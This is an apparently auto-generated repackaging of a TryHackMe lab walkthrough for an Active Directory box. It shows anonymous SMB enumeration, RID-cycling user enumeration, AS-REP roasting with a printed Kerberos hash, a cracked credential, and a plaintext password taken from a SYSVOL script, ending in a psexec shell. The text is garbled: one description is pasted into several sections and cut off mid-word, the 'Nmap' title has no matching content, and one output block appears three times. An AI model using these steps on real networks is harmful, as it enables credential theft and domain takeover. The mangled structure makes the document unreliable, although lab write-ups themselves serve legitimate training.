# Nmap

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-71362FB38642C667`
> Repository: munazzir/Tryhackme-Writeup
> Original path: VulnNet:Roasted.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/VulnNet:Roasted.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

IPC$ is readble, readable IPC$ means user enumeration Take "SidTypeUser" separatly those are available users Now we habe kerbros hash for user 't-skid' crack that hash and get password With this Kerbros password we can try to get other hashes from different users, we try all the users only this give output "enterprise-core-vn" Hash saved in file now we need to crack that using John also Now login using evil-winrm Now we have one user and password using this we can enumerate SMB again it will lead to root.

## Concept

IPC$ is readble, readable IPC$ means user enumeration Take "SidTypeUser" separatly those are available users Now we habe kerbros hash for user 't-skid' crack that hash and get password With this Kerbros password we can try to get other hashes from different users, we try all the users only this give output "enterprise-core-vn" Hash saved in file now we need to crack that using John also Now login using evil-winrm Now we have one user and password using this we can enumerate SMB again it will lead to root.

## Objective

Reproduce the documented solution for Nmap and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- USER FLAG
- USER FLAG (command 2)
- USER FLAG (command 3)
- ROOT FLAG

## Tools

nmap, file, john, smbclient, evil-winrm

## Phases

### flag_recovery: USER FLAG

IPC$ is readble, readable IPC$ means user enumeration Take "SidTypeUser" separatly those are available users Now we habe kerbros hash for user 't-skid' crack that hash and get password With this Kerbros password we can try to get other hashes from different users, we try all the users only this give output "enterprise-core-vn" Hash saved in file now we need to crack that using John also Now login using evil-winrm Now we have one user and password using this we can enumerate SMB again it will lea

Documented artifact:
smbmap -H vulnnet.thm -u anonymous

Disk                                                    Permissions     Comment
----                                                    -----------     -------
ADMIN$                                                  NO ACCESS       Remote Admin
C$                                                      NO ACCESS       Default share
IPC$                                                    READ ONLY       Remote IPC
NETLOGON                                                NO ACCESS       Logon server share 
SYSVOL                                                  NO ACCESS       Logon server share 
VulnNet-Business-Anonymous                              READ ONLY       VulnNet Business Sharing
VulnNet-Enterprise-Anonymous                            READ ONLY       VulnNet Enterprise Sharing

**Expected:** GetNPUsers.py 'VULNNET-RST/' -usersfile user.txt -no-pass -dc-ip vulnnet.thm

[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Guest doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
[-] User WIN-2BO8M1OE1M1$ doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User enterprise-core-vn doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User a-whitehat doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$t-skid@VULNNET-RST:059a61f063ab90a19de3b23e1625cba5$96a15722de2e556de5c01ca3e09cb4a329ec24f9aaf37f206b2a40dd34e701603d2ff11fc733ada501bd4280d3717196d5b6d40639c4a39121e96d640cd2c1686a46b385586f6e63079e6dce3d74f80b985cd1126a8ce8962aeab74a9c3a5c4ff519d1e305b15e41271258ecf95c4bd71232a9238a5efcab3b5e67bfc5db197d907727d68960c7caef739e737fc81ee3d779d9f0f603a16a365398f37d6fbcf5910c09500d114289c39f6179cad1885359d41ed0cc94d0c98127c136d9ac06a2eab33ff2f48d6a6939f0612e86f3e64e164cd066812dcc8684f41160ec95

### flag_recovery: USER FLAG (command 2)

IPC$ is readble, readable IPC$ means user enumeration Take "SidTypeUser" separatly those are available users Now we habe kerbros hash for user 't-skid' crack that hash and get password With this Kerbros password we can try to get other hashes from different users, we try all the users only this give output "enterprise-core-vn" Hash saved in file now we need to crack that using John also Now login using evil-winrm Now we have one user and password using this we can enumerate SMB again it will lea

Documented artifact:
lookupsid.py anonymous@vulnnet.thm

498: VULNNET-RST\Enterprise Read-only Domain Controllers (SidTypeGroup)
500: VULNNET-RST\Administrator (SidTypeUser)
501: VULNNET-RST\Guest (SidTypeUser)
502: VULNNET-RST\krbtgt (SidTypeUser)
512: VULNNET-RST\Domain Admins (SidTypeGroup)
513: VULNNET-RST\Domain Users (SidTypeGroup)
514: VULNNET-RST\Domain Guests (SidTypeGroup)
515: VULNNET-RST\Domain Computers (SidTypeGroup)
516: VULNNET-RST\Domain Controllers (SidTypeGroup)
517: VULNNET-RST\Cert Publishers (SidTypeAlias)
518: VULNNET-RST\Schema Admins (SidTypeGroup)
519: VULNNET-RST\Enterprise Admins (SidTypeGroup)
520: VULNNET-RST\Group Policy Creator Owners (SidTypeGroup)
521: VULNNET-RST\Read-only Domain Controllers (SidTypeGroup)
522: VULNNET-RST\Cloneable Domain Controllers (SidTypeGroup)
525: VULNNET-RST\Protected Users (SidTypeGroup)
526: VULNNET-RST\Key Admins (SidTypeGroup)
527: VULNNET-RST\Enterprise Key Admins (SidTypeGroup)
553: VULNNET-RST\RAS and IAS Servers (Sid

**Expected:** GetNPUsers.py 'VULNNET-RST/' -usersfile user.txt -no-pass -dc-ip vulnnet.thm

[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Guest doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
[-] User WIN-2BO8M1OE1M1$ doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User enterprise-core-vn doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User a-whitehat doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$t-skid@VULNNET-RST:059a61f063ab90a19de3b23e1625cba5$96a15722de2e556de5c01ca3e09cb4a329ec24f9aaf37f206b2a40dd34e701603d2ff11fc733ada501bd4280d3717196d5b6d40639c4a39121e96d640cd2c1686a46b385586f6e63079e6dce3d74f80b985cd1126a8ce8962aeab74a9c3a5c4ff519d1e305b15e41271258ecf95c4bd71232a9238a5efcab3b5e67bfc5db197d907727d68960c7caef739e737fc81ee3d779d9f0f603a16a365398f37d6fbcf5910c09500d114289c39f6179cad1885359d41ed0cc94d0c98127c136d9ac06a2eab33ff2f48d6a6939f0612e86f3e64e164cd066812dcc8684f41160ec95

### flag_recovery: USER FLAG (command 3)

IPC$ is readble, readable IPC$ means user enumeration Take "SidTypeUser" separatly those are available users Now we habe kerbros hash for user 't-skid' crack that hash and get password With this Kerbros password we can try to get other hashes from different users, we try all the users only this give output "enterprise-core-vn" Hash saved in file now we need to crack that using John also Now login using evil-winrm Now we have one user and password using this we can enumerate SMB again it will lea

```bash
cat users.txt

Administrator
Guest
kbtgt
WIN-2BO8M1OE1M1$
enterprise-core-vn
a-whitehat
t-skid
j-goldenhand
j-leet
```

**Expected:** GetNPUsers.py 'VULNNET-RST/' -usersfile user.txt -no-pass -dc-ip vulnnet.thm

[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Guest doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
[-] User WIN-2BO8M1OE1M1$ doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User enterprise-core-vn doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User a-whitehat doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$t-skid@VULNNET-RST:059a61f063ab90a19de3b23e1625cba5$96a15722de2e556de5c01ca3e09cb4a329ec24f9aaf37f206b2a40dd34e701603d2ff11fc733ada501bd4280d3717196d5b6d40639c4a39121e96d640cd2c1686a46b385586f6e63079e6dce3d74f80b985cd1126a8ce8962aeab74a9c3a5c4ff519d1e305b15e41271258ecf95c4bd71232a9238a5efcab3b5e67bfc5db197d907727d68960c7caef739e737fc81ee3d779d9f0f603a16a365398f37d6fbcf5910c09500d114289c39f6179cad1885359d41ed0cc94d0c98127c136d9ac06a2eab33ff2f48d6a6939f0612e86f3e64e164cd066812dcc8684f41160ec95

### flag_recovery: ROOT FLAG

SYSVOL is readable we can login into SMB using creds and look for files We can check for any saved password and we will find it We found creds using that enumerate SMB again We have write access to SMB as Administrator, so we can spawn shell using psexec

Documented artifact:
smbmap -H vulnnet.thm -u 'enterprise-core-vn' -p 'ry=ibfkfv,s6h,'

Disk                                                    Permissions     Comment
----                                                    -----------     -------
ADMIN$                                                  NO ACCESS       Remote Admin
C$                                                      NO ACCESS       Default share
IPC$                                                    READ ONLY       Remote IPC
NETLOGON                                                READ ONLY       Logon server share 
SYSVOL                                                  READ ONLY       Logon server share 
VulnNet-Business-Anonymous                              READ ONLY       VulnNet Business Sharing
VulnNet-Enterprise-Anonymous                            READ ONLY       VulnNet Enterprise Sharing

### flag_recovery: ROOT FLAG (command 2)

SYSVOL is readable we can login into SMB using creds and look for files We can check for any saved password and we will find it We found creds using that enumerate SMB again We have write access to SMB as Administrator, so we can spawn shell using psexec

```bash
smbclient //vulnnet.thm/SYSVOL --user=enterprise-core-vn%ry=ibfkfv,s6h,

smb: \vulnnet-rst.local\scripts\> get ResetPassword.vbs
```

### flag_recovery: ROOT FLAG (command 3)

SYSVOL is readable we can login into SMB using creds and look for files We can check for any saved password and we will find it We found creds using that enumerate SMB again We have write access to SMB as Administrator, so we can spawn shell using psexec

```bash
cat ResetPassword.vbs

[...]
strUserNTName = "a-whitehat"
strPassword = "bNdKVkjv3RR9ht"
[...]
```

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `VulnNet:Roasted.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/VulnNet:Roasted.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
